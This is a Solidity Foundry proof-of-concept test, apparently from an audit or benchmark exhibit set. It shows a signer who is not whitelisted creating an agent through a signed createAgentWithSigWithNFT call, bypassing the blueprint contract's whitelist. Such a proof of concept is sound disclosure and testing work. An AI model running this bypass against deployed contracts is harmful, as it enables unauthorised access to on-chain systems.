// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_485_L03_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        uint256 pk = 0xA11CE;
        address signer = vm.addr(pk);
        uint256 tokenId = 1;

        _setupNFT(signer, tokenId);

        assertFalse(blueprint.isWhitelistUser(signer), "signer already whitelisted");

        string memory base64Proposal = "proposal";
        string memory serverURL = "https://example.com";
        bytes memory signature = _signDeployment(pk, base64Proposal, serverURL);

        bytes memory data = abi.encodeWithSignature(
            "createAgentWithSigWithNFT(bytes32,string,address,string,bytes,uint256)",
            projectId,
            base64Proposal,
            address(0),
            serverURL,
            signature,
            tokenId
        );

        bool ok = _bypass("nonWhitelistedCreatesAgent", address(blueprint), data);
        assertTrue(ok, "bypass failed");

        bytes32 reqId = blueprint.getLatestDeploymentRequestID(signer);
        assertTrue(reqId != bytes32(0), "agent not created");
        assertFalse(blueprint.isWhitelistUser(signer), "signer should not be whitelisted");
    }

    function _setupNFT(address signer, uint256 tokenId) private {
        MockERC721 nft = new MockERC721();
        nft.mint(signer, tokenId);
        blueprint.setNFTContractAddress(address(nft));
    }

    function _signDeployment(uint256 pk, string memory base64Proposal, string memory serverURL)
        private
        view
        returns (bytes memory)
    {
        bytes32 digest = blueprint.getRequestDeploymentDigest(projectId, base64Proposal, serverURL);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(pk, digest);
        return abi.encodePacked(r, s, v);
    }
}
